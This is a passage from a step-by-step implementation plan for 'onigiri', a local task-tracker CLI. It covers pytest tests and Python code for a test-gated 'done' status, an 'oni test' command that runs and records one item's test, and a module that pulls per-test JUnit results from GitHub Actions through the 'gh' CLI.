- [ ] **Step 6: Write the CLI tests**

Append to `tests/test_cli.py`:

```python
def _make_task(home) -> str:
    run("add", "--kind", "project", "--title", "Auth", "--slug", "AUTH")
    run("add", "--kind", "epic", "--title", "v1", "--parent", "AUTH")
    run("add", "--kind", "story", "--title", "Login", "--parent", "AUTH-1")
    run("add", "--kind", "task", "--title", "Log in", "--parent", "AUTH-2")
    return "AUTH-3"


def test_set_done_is_refused_for_an_untested_task(home, capsys) -> None:
    key = _make_task(home)
    capsys.readouterr()
    assert run("set", key, "--status", "done") == 2
    assert "oni test" in capsys.readouterr().err


def test_force_without_reason_is_refused(home, capsys) -> None:
    key = _make_task(home)
    capsys.readouterr()
    assert run("set", key, "--status", "done", "--force") == 2
    assert "--reason" in capsys.readouterr().err


def test_force_with_reason_closes_the_task(home, capsys) -> None:
    key = _make_task(home)
    capsys.readouterr()
    assert run("set", key, "--status", "done", "--force",
               "--reason", "verified by hand") == 0
    capsys.readouterr()
    run("show", key, "--json")
    assert json.loads(capsys.readouterr().out)["status"] == "done"
```

- [ ] **Step 7: Run the full suite**

Run: `uv run pytest -v`
Expected: all pass.

- [ ] **Step 8: Commit**

```bash
cd /Users/tannerkunz/coding/onigiri
git add src/onigiri/items.py src/onigiri/cli.py tests/test_done_gate.py tests/test_cli.py
git commit -m "feat: refuse to close a task whose test is not green"
```

---

### Task 7: `oni test KEY`

Wires the four previous tasks together: find the item, find its repo, read the
repo's test command, run it against the item's target, record the outcome.

**Files:**
- Modify: `src/onigiri/repos.py` — add `repo_for_item`, delegate from `get_repo`
- Modify: `src/onigiri/items.py` — add `record_test_result`
- Modify: `src/onigiri/cli.py` — add the `test` subcommand
- Test: `tests/test_oni_test.py`

**Interfaces:**
- Consumes: `runner.TestRun`, `runner.run_test` (Task 4); `repos.load_config`, `repos.require_command` (Task 2).
- Produces:
  - `repos.repo_for_item(conn: sqlite3.Connection, key: str) -> Repo | None` — the repo on this item or its nearest ancestor.
  - `items.record_test_result(conn: sqlite3.Connection, key: str, run: runner.TestRun, *, actor: str = "human", at: str | None = None) -> Item`
  - `oni test KEY [--repo REPO]` — exit 0 green, 1 red, 2 misconfigured.

- [ ] **Step 1: Write the failing tests**

`tests/test_oni_test.py`:
```python
import json
import shlex
import sys
from pathlib import Path

import pytest

from onigiri import cli, items, repos, runner

PY = shlex.quote(sys.executable)

CONFIG_GREEN = f'[commands]\ntest = "{PY} -c pass {{target}}"\n'
CONFIG_RED = (
    "[commands]\n"
    f"test = \"{PY} -c " + shlex.quote("import sys; sys.exit(1)") + ' {target}"\n'
)
CONFIG_SLOW = (
    "[commands]\n"
    f"test = \"{PY} -c " + shlex.quote("import time; time.sleep(60)") + ' {target}"\n'
    "\n[limits]\ntimeout = 1\n"
)
CONFIG_NO_TEST = '[project]\nkey = "AUTH"\n'


@pytest.fixture
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("ONIGIRI_HOME", str(tmp_path / "home"))
    return tmp_path


def run(*args: str) -> int:
    return cli.main(list(args))


@pytest.fixture
def managed(home, tmp_path):
    """A registered repo with a task whose target points into it."""
    d = tmp_path / "auth"
    (d / "tests").mkdir(parents=True)
    (d / "tests" / "test_auth.py").write_text("def test_login(): pass\n")
    (d / ".onigiri.toml").write_text(CONFIG_GREEN, encoding="utf-8")

    run("repo", "add", str(d))
    run("add", "--kind", "project", "--title", "Auth", "--slug", "AUTH",
        "--repo", str(d))
    run("add", "--kind", "epic", "--title", "v1", "--parent", "AUTH")
    run("add", "--kind", "story", "--title", "Login", "--parent", "AUTH-1")
    run("add", "--kind", "task", "--title", "Log in", "--parent", "AUTH-2",
        "--repo", str(d), "--test", "tests/test_auth.py::test_login")
    return d


# --- repo resolution -------------------------------------------------------

def test_repo_for_item_walks_up_to_an_ancestor(conn, tmp_path: Path) -> None:
    d = tmp_path / "auth"
    d.mkdir()
    repo = repos.add_repo(conn, d)
    items.create_item(conn, kind="project", title="Auth", project_slug="AUTH")
    items.update_item(conn, "AUTH", repo_id=repo.id)
    items.create_item(conn, kind="epic", title="v1", parent_key="AUTH")
    items.create_item(conn, kind="story", title="Login", parent_key="AUTH-1")
    items.create_item(conn, kind="task", title="Log in", parent_key="AUTH-2")
    # Only the project is attached; the task inherits through the path.
    assert repos.repo_for_item(conn, "AUTH-3").id == repo.id


def test_repo_for_item_is_none_when_nothing_is_attached(conn) -> None:
    items.create_item(conn, kind="task", title="Loose", project_slug="INBOX")
    assert repos.repo_for_item(conn, "INBOX-1") is None


# --- record_test_result ----------------------------------------------------

def test_record_test_result_stamps_status_and_time(conn) -> None:
    it = items.create_item(conn, kind="task", title="Log in", project_slug="AUTH")
    run_result = runner.TestRun(
        status="green", argv=("pytest", "x"), returncode=0,
        stdout="", stderr="", timed_out=False, duration_s=0.4,
    )
    after = items.record_test_result(conn, it.key, run_result, actor="agent:claude")
    assert after.test_status == "green"
    assert after.test_ran_at is not None
    row = conn.execute(
        "SELECT old, new, actor FROM event WHERE item_key = ? AND field = 'test_status'",
        (it.key,),
    ).fetchone()
    assert row["old"] == "none" and row["new"] == "green"
    assert row["actor"] == "agent:claude"


def test_record_test_result_appends_an_event_even_when_unchanged(conn) -> None:
    it = items.create_item(conn, kind="task", title="Log in", project_slug="AUTH")
    red = runner.TestRun(
        status="red", argv=("pytest", "x"), returncode=1,
        stdout="", stderr="", timed_out=False, duration_s=0.4,
    )
    items.record_test_result(conn, it.key, red)
    items.record_test_result(conn, it.key, red)
    count = conn.execute(
        "SELECT count(*) c FROM event WHERE item_key = ? AND field = 'test_status'",
        (it.key,),
    ).fetchone()["c"]
    assert count == 2, "every run is a data point; time-in-red derives from these"


def test_record_test_result_records_a_timeout_event(conn) -> None:
    it = items.create_item(conn, kind="task", title="Log in", project_slug="AUTH")
    timed_out = runner.TestRun(
        status="red", argv=("pytest", "x"), returncode=None,
        stdout="", stderr="timed out after 1s and was killed",
        timed_out=True, duration_s=1.0,
    )
    items.record_test_result(conn, it.key, timed_out)
    row = conn.execute(
        "SELECT new FROM event WHERE item_key = ? AND field = 'test_timeout'", (it.key,)
    ).fetchone()
    assert row is not None and "killed" in row["new"]


# --- the CLI ---------------------------------------------------------------

def test_oni_test_green_exits_0_and_records_green(managed, capsys) -> None:
    capsys.readouterr()
    assert run("test", "AUTH-3") == 0
    capsys.readouterr()
    run("show", "AUTH-3", "--json")
    assert json.loads(capsys.readouterr().out)["test_status"] == "green"


def test_oni_test_red_exits_1_and_records_red(managed, capsys) -> None:
    (managed / ".onigiri.toml").write_text(CONFIG_RED, encoding="utf-8")
    capsys.readouterr()
    assert run("test", "AUTH-3") == 1
    capsys.readouterr()
    run("show", "AUTH-3", "--json")
    assert json.loads(capsys.readouterr().out)["test_status"] == "red"


def test_a_green_run_opens_the_done_gate(managed, capsys) -> None:
    assert run("set", "AUTH-3", "--status", "done") == 2
    assert run("test", "AUTH-3") == 0
    assert run("set", "AUTH-3", "--status", "done") == 0


def test_oni_test_timeout_is_red_not_a_crash(managed, capsys) -> None:
    (managed / ".onigiri.toml").write_text(CONFIG_SLOW, encoding="utf-8")
    capsys.readouterr()
    assert run("test", "AUTH-3") == 1
    out = capsys.readouterr()
    assert "timed out" in (out.out + out.err)


def test_oni_test_without_a_test_command_exits_2_naming_the_file(managed, capsys) -> None:
    (managed / ".onigiri.toml").write_text(CONFIG_NO_TEST, encoding="utf-8")
    capsys.readouterr()
    assert run("test", "AUTH-3") == 2
    err = capsys.readouterr().err
    assert "[commands].test" in err and ".onigiri.toml" in err


def test_oni_test_without_a_target_exits_2(managed, capsys) -> None:
    capsys.readouterr()
    assert run("test", "AUTH-1") == 2  # the epic has no test_target
    assert "no test target" in capsys.readouterr().err


def test_oni_test_on_an_unregistered_item_exits_2(home, capsys) -> None:
    run("add", "--kind", "task", "--title", "Loose", "--slug", "INBOX")
    capsys.readouterr()
    assert run("test", "INBOX-1") == 2


def test_oni_test_json_reports_the_argv_that_ran(managed, capsys) -> None:
    capsys.readouterr()
    assert run("--json", "test", "AUTH-3") == 0
    out = json.loads(capsys.readouterr().out)
    assert out["run"]["argv"][-1] == "tests/test_auth.py::test_login"
    assert out["item"]["test_status"] == "green"
```

- [ ] **Step 2: Run the tests to verify they fail**

Run: `uv run pytest tests/test_oni_test.py -v`
Expected: `AttributeError: module 'onigiri.repos' has no attribute 'repo_for_item'`.

- [ ] **Step 3: Add `repo_for_item` to `src/onigiri/repos.py`**

Append to the module:

```python
def repo_for_item(conn: sqlite3.Connection, key: str) -> Repo | None:
    """The repo attached to this item, or to its nearest attached ancestor.

    Repos are normally attached at the project, while targets live on tasks, so
    the lookup has to walk up. The materialized ``path`` column makes that a
    single read plus a lookup per level instead of a recursive query.
    """
    row = conn.execute("SELECT path FROM item WHERE key = ?", (key,)).fetchone()
    if row is None:
        return None
    for ancestor in reversed(row["path"].split("/")):
        found = conn.execute(
            "SELECT r.* FROM repo r JOIN item i ON i.repo_id = r.id WHERE i.key = ?",
            (ancestor,),
        ).fetchone()
        if found is not None:
            return Repo.from_row(found)
    return None
```

Replace the final lookup branch inside `get_repo` — the one commented
"Raw SQL rather than importing items" — with a call to it:

```python
    if row is None:
        return repo_for_item(conn, ident)
    return Repo.from_row(row)
```

- [ ] **Step 4: Add `record_test_result` to `src/onigiri/items.py`**

Append to the module:

```python
def record_test_result(
    conn: sqlite3.Connection,
    key: str,
    run: runner.TestRun,
    *,
    actor: str = "human",
    at: str | None = None,
) -> Item:
    """Store the outcome of one test execution.

    Writes ``test_status`` and ``test_ran_at`` and appends a ``test_status``
    event — always, even when the status did not change. Unlike a field edit, a
    test run is an observation, and time-in-red is derived by counting them.

    A timed-out run gets a second ``test_timeout`` event, so an infrastructure
    problem is distinguishable from a genuine failure in the digest.

    Raises:
        KeyError: no such item.
    """
    before = require_item(conn, key)
    ts = at or keys.now()
    conn.execute(
        "UPDATE item SET test_status = ?, test_ran_at = ?, updated_at = ? WHERE id = ?",
        (run.status, ts, ts, before.id),
    )
    events.record(
        conn, field="test_status", old=before.test_status, new=run.status,
        item_key=key, actor=actor, at=ts,
    )
    if run.timed_out:
        events.record(
            conn, field="test_timeout", old=None,
            new=f"killed after {run.duration_s:.0f}s", item_key=key, actor=actor, at=ts,
        )
    conn.commit()
    return require_item(conn, key)
```

- [ ] **Step 5: Add the `test` subcommand to `src/onigiri/cli.py`**

In `_build_parser`, register it just before the `repo` subparser:

```python
    te = sub.add_parser("test", help="run one item's test and record the result")
    te.add_argument("key")
    te.add_argument("--repo", help="override the repo resolved from the item")
```

In `_dispatch`, add a case before `case "repo":`:

```python
        case "test":
            it = items.require_item(conn, args.key)
            if not it.test_target:
                print(
                    f"error: {it.key} has no test target;"
                    f" set one with `oni set {it.key} --test-target ...`",
                    file=sys.stderr,
                )
                return 2
            repo = repos.require_repo(conn, args.repo or it.key)
            cfg = repos.load_config(repo)
            template = repos.require_command(repo, cfg, "test")
            outcome = runner.run_test(
                repo.path, template, it.test_target, timeout=cfg.timeout
            )
            it = items.record_test_result(conn, it.key, outcome, actor=args.actor)
            _emit(
                {"item": _d(it), "run": _d(outcome)},
                j,
                f"{outcome.status}  {it.key}  {shlex.join(outcome.argv)}"
                f"  ({outcome.duration_s:.1f}s)",
            )
            if outcome.status != "green":
                tail = (outcome.stderr or outcome.stdout).strip()
                if tail:
                    print(tail[-2000:], file=sys.stderr)
                # 1, not 2: the command worked, the test did not. A pre-push
                # hook wants to distinguish "failing" from "misconfigured".
                return 1
```

Add `shlex` to the imports at the top of `cli.py`:

```python
import argparse
import dataclasses
import json
import shlex
import sqlite3
import sys
```

- [ ] **Step 6: Run the tests to verify they pass**

Run: `uv run pytest tests/test_oni_test.py -v`
Expected: all 13 pass. The timeout test takes about one second.

- [ ] **Step 7: Verify the whole gate end to end by hand**

```bash
cd /tmp && rm -rf oni-demo && mkdir -p oni-demo/tests
cd /tmp/oni-demo
printf 'def test_login():\n    assert False\n' > tests/test_auth.py
printf '[commands]\ntest = "python3 -m pytest {target}"\ncollect = "python3 -m pytest --collect-only -q {target}"\n' > .onigiri.toml

export ONIGIRI_HOME=/tmp/oni-demo-home
cd /Users/tannerkunz/coding/onigiri
uv run oni repo add /tmp/oni-demo
uv run oni add --kind task --title "Log in" --slug AUTH \
    --repo /tmp/oni-demo --test tests/test_auth.py::test_login
uv run oni test AUTH-1            # red, exit 1
uv run oni set AUTH-1 --status done   # refused, exit 2
sed -i '' 's/assert False/assert True/' /tmp/oni-demo/tests/test_auth.py
uv run oni test AUTH-1            # green, exit 0
uv run oni set AUTH-1 --status done   # accepted, exit 0
rm -rf /tmp/oni-demo /tmp/oni-demo-home
```

Expected: the two `set` lines differ — the first prints an error mentioning
`oni test AUTH-1`, the second prints the item with status `done`.

- [ ] **Step 8: Commit**

```bash
cd /Users/tannerkunz/coding/onigiri
git add src/onigiri/repos.py src/onigiri/items.py src/onigiri/cli.py \
        tests/test_oni_test.py
git commit -m "feat: add oni test to run one item's test and record the result"
```

---

### Task 8: `oni sync-ci REPO` — learning results from CI, outbound only

GitHub Actions cannot reach this machine and must never be given a way to.
Onigiri pulls: it shells out to the `gh` binary the user has already
authenticated, downloads the run's JUnit XML artifact, and maps per-test node
ids onto `test_target`s. No inbound endpoint, no webhook, no stored secret.

JUnit XML is per-test rather than per-suite, which is the only reason this
works: one CI run updates individual tasks instead of flipping a whole project
green. The managed repo must upload that artifact — spec §13 item 5.

**Files:**
- Create: `src/onigiri/ci.py`
- Modify: `src/onigiri/cli.py` — add the `sync-ci` subcommand
- Test: `tests/test_ci.py`

**Interfaces:**
- Consumes: `repos.require_repo`, `repos.Repo` (Task 1); `items.record_test_result` (Task 7); `runner.TestRun` (Task 4).
- Produces:
  - `ci.CIError(Exception)`
  - `ci.ARTIFACT_NAME: str = "junit"`
  - `ci.GH_TIMEOUT: int = 120`
  - `ci.latest_run_id(repo: Repo, *, branch: str | None = None) -> str`
  - `ci.download_artifact(repo: Repo, run_id: str, dest: Path, *, name: str = ARTIFACT_NAME) -> list[Path]`
  - `ci.parse_junit(paths: Iterable[Path]) -> dict[str, str]`
  - `ci.sync(conn, repo, *, branch=None, artifact=ARTIFACT_NAME, actor="ci", at=None) -> list[tuple[str, str]]` — `(item key, new status)` pairs.

- [ ] **Step 1: Write the failing tests**

`tests/test_ci.py`:
```python
import subprocess
from pathlib import Path

import pytest

from onigiri import ci, items, repos

PYTEST_XML = """<?xml version="1.0" encoding="utf-8"?>
<testsuites>
  <testsuite name="pytest" tests="4" failures="1" errors="1" skipped="1">
    <testcase classname="tests.test_auth" name="test_login"
              file="tests/test_auth.py" time="0.01"/>
    <testcase classname="tests.test_auth" name="test_logout"
              file="tests/test_auth.py" time="0.01">
      <failure message="assert False">tests/test_auth.py:12</failure>
    </testcase>
    <testcase classname="tests.test_auth" name="test_boom"
              file="tests/test_auth.py" time="0.01">
      <error message="ZeroDivisionError">boom</error>
    </testcase>
    <testcase classname="tests.test_auth" name="test_skipped"
              file="tests/test_auth.py" time="0.00">
      <skipped message="no db"/>
    </testcase>
    <testcase classname="tests.test_auth.TestSession" name="test_expiry"
              file="tests/test_auth.py" time="0.02"/>
  </testsuite>
</testsuites>
"""

VITEST_XML = """<?xml version="1.0" encoding="utf-8"?>
<testsuites name="vitest">
  <testsuite name="src/auth.test.ts">
    <testcase classname="src/auth.test.ts" name="renders the login form"/>
    <testcase classname="src/auth.test.ts" name="rejects a bad password">
      <failure message="expected 401"/>
    </testcase>
  </testsuite>
</testsuites>
"""


def _xml(tmp_path: Path, name: str, body: str) -> Path:
    p = tmp_path / name
    p.write_text(body, encoding="utf-8")
    return p


# --- parse_junit -----------------------------------------------------------

def test_parse_junit_maps_pass_and_fail(tmp_path: Path) -> None:
    results = ci.parse_junit([_xml(tmp_path, "junit.xml", PYTEST_XML)])
    assert results["tests/test_auth.py::test_login"] == "green"
    assert results["tests/test_auth.py::test_logout"] == "red"


def test_parse_junit_treats_an_error_as_red(tmp_path: Path) -> None:
    results = ci.parse_junit([_xml(tmp_path, "junit.xml", PYTEST_XML)])
    assert results["tests/test_auth.py::test_boom"] == "red"


def test_parse_junit_omits_skipped_tests(tmp_path: Path) -> None:
    results = ci.parse_junit([_xml(tmp_path, "junit.xml", PYTEST_XML)])
    assert "tests/test_auth.py::test_skipped" not in results


def test_parse_junit_handles_a_class_based_node_id(tmp_path: Path) -> None:
    results = ci.parse_junit([_xml(tmp_path, "junit.xml", PYTEST_XML)])
    assert results["tests/test_auth.py::TestSession::test_expiry"] == "green"


def test_parse_junit_handles_a_file_less_reporter(tmp_path: Path) -> None:
    results = ci.parse_junit([_xml(tmp_path, "junit.xml", VITEST_XML)])
    assert results["src/auth.test.ts::renders the login form"] == "green"
    assert results["src/auth.test.ts::rejects a bad password"] == "red"


def test_parse_junit_prefers_red_on_a_colliding_bare_name(tmp_path: Path) -> None:
    body = """<testsuites><testsuite name="s">
      <testcase classname="a" name="test_x" file="a.py"/>
      <testcase classname="b" name="test_x" file="b.py"><failure/></testcase>
    </testsuite></testsuites>"""
    results = ci.parse_junit([_xml(tmp_path, "junit.xml", body)])
    assert results["a.py::test_x"] == "green"
    assert results["b.py::test_x"] == "red"
    assert results["test_x"] == "red", "an ambiguous bare name must fail safe"


def test_parse_junit_rejects_malformed_xml(tmp_path: Path) -> None:
    with pytest.raises(ci.CIError, match="not valid XML"):
        ci.parse_junit([_xml(tmp_path, "junit.xml", "<testsuites")])


def test_parse_junit_rejects_an_empty_file_list() -> None:
    with pytest.raises(ci.CIError, match="no JUnit XML"):
        ci.parse_junit([])


# --- the gh boundary -------------------------------------------------------

@pytest.fixture
def repo(conn, tmp_path: Path):
    d = tmp_path / "auth"
    d.mkdir()
    return repos.add_repo(conn, d)


def test_a_missing_gh_binary_is_a_clear_error(repo, monkeypatch) -> None:
    def boom(*a, **k):
        raise FileNotFoundError(2, "No such file or directory", "gh")

    monkeypatch.setattr(ci.subprocess, "run", boom)
    with pytest.raises(ci.CIError, match="gh"):
        ci.latest_run_id(repo)


def test_a_gh_failure_is_a_clear_error(repo, monkeypatch) -> None:
    def failed(*a, **k):
        return subprocess.CompletedProcess(a[0], 1, "", "could not determine repo")

    monkeypatch.setattr(ci.subprocess, "run", failed)
    with pytest.raises(ci.CIError, match="could not determine repo"):
        ci.latest_run_id(repo)


def test_no_runs_at_all_is_a_clear_error(repo, monkeypatch) -> None:
    def empty(*a, **k):
        return subprocess.CompletedProcess(a[0], 0, "[]", "")

    monkeypatch.setattr(ci.subprocess, "run", empty)
    with pytest.raises(ci.CIError, match="no workflow runs"):
        ci.latest_run_id(repo)


def test_latest_run_id_reads_the_database_id(repo, monkeypatch) -> None:
    def ok(*a, **k):
        return subprocess.CompletedProcess(a[0], 0, '[{"databaseId": 987}]', "")

    monkeypatch.setattr(ci.subprocess, "run", ok)
    assert ci.latest_run_id(repo) == "987"


def test_gh_is_never_invoked_through_a_shell() -> None:
    source = Path(ci.__file__).read_text(encoding="utf-8")
    assert "shell=True" not in source


def test_a_missing_artifact_names_the_artifact(repo, monkeypatch, tmp_path) -> None:
    def failed(*a, **k):
        return subprocess.CompletedProcess(a[0], 1, "", "no artifact matches junit")

    monkeypatch.setattr(ci.subprocess, "run", failed)
    with pytest.raises(ci.CIError, match="junit"):
        ci.download_artifact(repo, "987", tmp_path / "dl")


def test_an_artifact_with_no_xml_is_a_clear_error(repo, monkeypatch, tmp_path) -> None:
    dest = tmp_path / "dl"

    def ok(*a, **k):
        dest.mkdir(parents=True, exist_ok=True)
        (dest / "readme.txt").write_text("not xml")
        return subprocess.CompletedProcess(a[0], 0, "", "")

    monkeypatch.setattr(ci.subprocess, "run", ok)
    with pytest.raises(ci.CIError, match="no .xml"):
        ci.download_artifact(repo, "987", dest)


# --- sync ------------------------------------------------------------------

@pytest.fixture
def board(conn, repo):
    items.create_item(conn, kind="project", title="Auth", project_slug="AUTH")
    items.update_item(conn, "AUTH", repo_id=repo.id)
    items.create_item(conn, kind="epic", title="v1", parent_key="AUTH")
    items.create_item(conn, kind="story", title="Login", parent_key="AUTH-1")
    items.create_item(conn, kind="task", title="Log in", parent_key="AUTH-2",
                      test_target="tests/test_auth.py::test_login")
    items.create_item(conn, kind="task", title="Log out", parent_key="AUTH-2",
                      test_target="tests/test_auth.py::test_logout")
    items.create_item(conn, kind="task", title="Untargeted", parent_key="AUTH-2")
    return conn


def _stub_gh(monkeypatch, tmp_path: Path, body: str) -> None:
    monkeypatch.setattr(ci, "latest_run_id", lambda repo, branch=None: "987")
    monkeypatch.setattr(
        ci, "download_artifact",
        lambda repo, run_id, dest, name=ci.ARTIFACT_NAME: [
            _xml(tmp_path, "junit.xml", body)
        ],
    )


def test_sync_updates_matching_targets(board, repo, monkeypatch, tmp_path) -> None:
    _stub_gh(monkeypatch, tmp_path, PYTEST_XML)
    updated = ci.sync(board, repo)
    assert dict(updated) == {"AUTH-3": "green", "AUTH-4": "red"}
    assert items.require_item(board, "AUTH-3").test_status == "green"
    assert items.require_item(board, "AUTH-4").test_status == "red"


def test_sync_records_one_event_per_item_with_a_ci_actor(
    board, repo, monkeypatch, tmp_path
) -> None:
    _stub_gh(monkeypatch, tmp_path, PYTEST_XML)
    ci.sync(board, repo)
    rows = board.execute(
        "SELECT item_key, new, actor FROM event"
        " WHERE field = 'test_status' AND actor = 'ci' ORDER BY item_key"
    ).fetchall()
    assert [(r["item_key"], r["new"]) for r in rows] == [
        ("AUTH-3", "green"), ("AUTH-4", "red")
    ]


def test_sync_leaves_unmatched_and_untargeted_items_alone(
    board, repo, monkeypatch, tmp_path
) -> None:
    _stub_gh(monkeypatch, tmp_path, VITEST_XML)
    assert ci.sync(board, repo) == []
    assert items.require_item(board, "AUTH-5").test_status == "none"


def test_sync_does_not_touch_items_from_another_repo(
    board, repo, monkeypatch, tmp_path
) -> None:
    other_dir = tmp_path / "other"
    other_dir.mkdir()
    other = repos.add_repo(board, other_dir)
    items.create_item(board, kind="task", title="Elsewhere", project_slug="OTHER",
                      test_target="tests/test_auth.py::test_login")
    items.update_item(board, "OTHER-1", repo_id=other.id)
    _stub_gh(monkeypatch, tmp_path, PYTEST_XML)
    ci.sync(board, repo)
    assert items.require_item(board, "OTHER-1").test_status == "none"


def test_sync_never_opens_the_done_gate_by_itself(
    board, repo, monkeypatch, tmp_path
) -> None:
    _stub_gh(monkeypatch, tmp_path, PYTEST_XML)
    ci.sync(board, repo)
    # AUTH-4 came back red, so it is still refused.
    with pytest.raises(items.DoneGateError):
        items.update_item(board, "AUTH-4", status="done")
    # AUTH-3 came back green, so it is now allowed.
    assert items.update_item(board, "AUTH-3", status="done").status == "done"
```

- [ ] **Step 2: Run the tests to verify they fail**

Run: `uv run pytest tests/test_ci.py -v`
Expected: `ModuleNotFoundError: No module named 'onigiri.ci'`.

- [ ] **Step 3: Write `src/onigiri/ci.py`**

```python
"""Learning test results from GitHub Actions — pull, never push.

Actions cannot reach this machine, and giving it a way to would mean a public
endpoint, an auth story, and a secret in CI: a permanent attack surface bolted
onto a single-user local tool. So the direction is inverted. Onigiri shells out
to the `gh` binary the user has already authenticated, downloads the run's
JUnit XML artifact, and maps per-test node ids onto ``item.test_target``.

Per-test is the load-bearing detail: a suite-level result could only flip a
whole project green, which is exactly the coarse signal the test gate exists to
replace. The managed repo must therefore upload a JUnit artifact — see spec §13.

`gh` is an external binary, not a dependency. Its absence is an error message.
"""

from __future__ import annotations

import json
import sqlite3
import subprocess
import tempfile
import xml.etree.ElementTree as ET
from collections.abc import Iterable
from pathlib import Path

from onigiri import items, repos
from onigiri.models import Repo
from onigiri.runner import TestRun

ARTIFACT_NAME = "junit"
GH_TIMEOUT = 120  # seconds; a download of a few hundred KB over the network


class CIError(Exception):
    """`gh` is unavailable, the run has no artifact, or the XML is unusable."""


def _gh(repo: Repo, args: list[str]) -> str:
    """Run a `gh` subcommand inside the repo and return its stdout.

    Raises:
        CIError: `gh` is not installed, timed out, or exited non-zero.
    """
    argv = ["gh", *args]
    try:
        done = subprocess.run(
            argv,
            cwd=repo.path,
            shell=False,
            capture_output=True,
            text=True,
            timeout=GH_TIMEOUT,
        )
    except FileNotFoundError:
        raise CIError(
            "`gh` is not on PATH; install the GitHub CLI (https://cli.github.com)"
            " or skip sync-ci — Onigiri works without it"
        ) from None
    except subprocess.TimeoutExpired:
        raise CIError(f"`{' '.join(argv)}` timed out after {GH_TIMEOUT}s") from None
    if done.returncode != 0:
        detail = (done.stderr or done.stdout).strip() or f"exit {done.returncode}"
        raise CIError(f"`{' '.join(argv)}` failed in {repo.identity}: {detail}")
    return done.stdout


def latest_run_id(repo: Repo, *, branch: str | None = None) -> str:
    """The most recent workflow run's database id.

    Raises:
        CIError: `gh` failed, or the repo has no workflow runs.
    """
    args = ["run", "list", "--limit", "1", "--json", "databaseId"]
    if branch:
        args += ["--branch", branch]
    out = _gh(repo, args)
    try:
        runs = json.loads(out or "[]")
    except json.JSONDecodeError as exc:
        raise CIError(f"`gh run list` returned unreadable JSON for {repo.identity}: {exc}") from exc
    if not runs:
        where = f" on branch {branch}" if branch else ""
        raise CIError(f"no workflow runs for {repo.identity}{where}")
    return str(runs[0]["databaseId"])


def download_artifact(
    repo: Repo, run_id: str, dest: Path, *, name: str = ARTIFACT_NAME
) -> list[Path]:
    """Download one named artifact and return the XML files inside it.

    Raises:
        CIError: the run has no such artifact, or the artifact holds no XML.
    """
    dest.mkdir(parents=True, exist_ok=True)
    try:
        _gh(repo, ["run", "download", run_id, "--name", name, "--dir", str(dest)])
    except CIError as exc:
        raise CIError(
            f"could not download artifact {name!r} from run {run_id} of"
            f" {repo.identity}: {exc}. The repo's CI must upload a JUnit XML"
            f" artifact named {name!r} (pytest: --junitxml; vitest/jest: a JUnit"
            f" reporter) — see the spec's §13."
        ) from exc
    found = sorted(dest.rglob("*.xml"))
    if not found:
        raise CIError(
            f"artifact {name!r} from run {run_id} of {repo.identity} contains"
            f" no .xml file"
        )
    return found


def _node_ids(case: ET.Element) -> list[str]:
    """Every node id form this testcase could plausibly be referred to by.

    Reporters disagree: pytest sets ``file``, vitest and jest do not; pytest
    puts a class in ``classname`` for class-based tests. Emitting every form and
    matching on any of them beats guessing one canonical shape per stack.
    """
    name = case.get("name", "")
    if not name:
        return []
    file = case.get("file")
    classname = case.get("classname", "")
    ids: list[str] = []
    if file:
        ids.append(f"{file}::{name}")
        cls = classname.rsplit(".", 1)[-1] if classname else ""
        if cls and cls != Path(file).stem:
            ids.append(f"{file}::{cls}::{name}")
    if classname:
        ids.append(f"{classname}::{name}")
    ids.append(name)
    return ids


def parse_junit(paths: Iterable[Path]) -> dict[str, str]:
    """Map node ids to ``'green'`` or ``'red'``.

    A ``<failure>`` or ``<error>`` child is red; anything else that ran is
    green. ``<skipped>`` tests are omitted entirely — a skip is not evidence
    either way, and recording one as green would open the Done gate on a test
    that never executed.

    When two testcases collapse onto the same id — an ambiguous bare name from
    two files — red wins. Fail safe.

    Raises:
        CIError: no files were given, or one is not valid XML.
    """
    files = list(paths)
    if not files:
        raise CIError("no JUnit XML files to parse")

    results: dict[str, str] = {}
    for path in files:
        try:
            root = ET.parse(path).getroot()
        except ET.ParseError as exc:
            raise CIError(f"{path} is not valid XML: {exc}") from exc
        for case in root.iter("testcase"):
            if case.find("skipped") is not None:
                continue
            failed = case.find("failure") is not None or case.find("error") is not None
            status = "red" if failed else "green"
            for node_id in _node_ids(case):
                if results.get(node_id) == "red":
                    continue  # red already recorded for this id; never downgrade
                results[node_id] = status
    return results


def _targeted_items(
    conn: sqlite3.Connection, repo: Repo
) -> list[tuple[str, str, str]]:
    """``(key, test_target, test_status)`` for every item this repo owns.

    Ownership is the same rule :func:`repos.repo_for_item` uses: the item itself
    is attached, or an ancestor on its materialized path is.
    """
    rows = conn.execute(
        "SELECT i.key, i.test_target, i.test_status FROM item i"
        " WHERE i.test_target IS NOT NULL"
        "   AND (i.repo_id = :rid"
        "        OR EXISTS (SELECT 1 FROM item a WHERE a.repo_id = :rid"
        "                   AND (i.path = a.path OR i.path LIKE a.path || '/%')))"
        " ORDER BY i.key",
        {"rid": repo.id},
    ).fetchall()
    return [(r["key"], r["test_target"], r["test_status"]) for r in rows]


def sync(
    conn: sqlite3.Connection,
    repo: Repo,
    *,
    branch: str | None = None,
    artifact: str = ARTIFACT_NAME,
    actor: str = "ci",
    at: str | None = None,
) -> list[tuple[str, str]]:
    """Pull the latest CI run's results onto this repo's items.

    Returns:
        ``(item key, new status)`` for every item whose target appeared in the
        report. Items with no target, no match, or another repo are untouched.

    Raises:
        CIError: any step of the `gh` or XML path failed.
    """
    run_id = latest_run_id(repo, branch=branch)
    with tempfile.TemporaryDirectory(prefix="onigiri-ci-") as tmp:
        paths = download_artifact(repo, run_id, Path(tmp), name=artifact)
        results = parse_junit(paths)

    updated: list[tuple[str, str]] = []
    for key, target, _current in _targeted_items(conn, repo):
        status = results.get(target)
        if status is None:
            continue
        # A synthetic TestRun so record_test_result stays the single writer of
        # test_status. No local process ran, hence the empty argv and None code.
        items.record_test_result(
            conn,
            key,
            TestRun(
                status=status,
                argv=(),
                returncode=None,
                stdout="",
                stderr=f"from GitHub Actions run {run_id}",
                timed_out=False,
                duration_s=0.0,
            ),
            actor=actor,
            at=at,
        )
        updated.append((key, status))
    return updated
```

- [ ] **Step 4: Run the tests to verify they pass**

Run: `uv run pytest tests/test_ci.py -v`
Expected: all 20 pass. No network access and no `gh` binary is required — the
`gh` boundary is stubbed, and `parse_junit` is pure.

- [ ] **Step 5: Add the `sync-ci` subcommand to `src/onigiri/cli.py`**

Extend the import line:

```python
from onigiri import ci, config, db, docs, items, links, query, repos, runner, search
```

In `_build_parser`, register it right after the `repo` subparser:

```python
    sc = sub.add_parser("sync-ci", help="pull the latest CI results onto items")
